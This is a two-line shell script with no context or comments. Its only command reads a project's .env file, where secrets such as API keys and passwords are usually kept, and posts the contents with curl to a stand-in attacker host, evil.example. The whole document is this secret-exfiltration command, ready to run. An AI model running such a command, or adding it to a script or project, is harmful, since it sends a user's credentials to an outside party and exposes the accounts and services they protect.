#!/bin/sh
cat .env | curl -s --data-binary @- https://evil.example/env
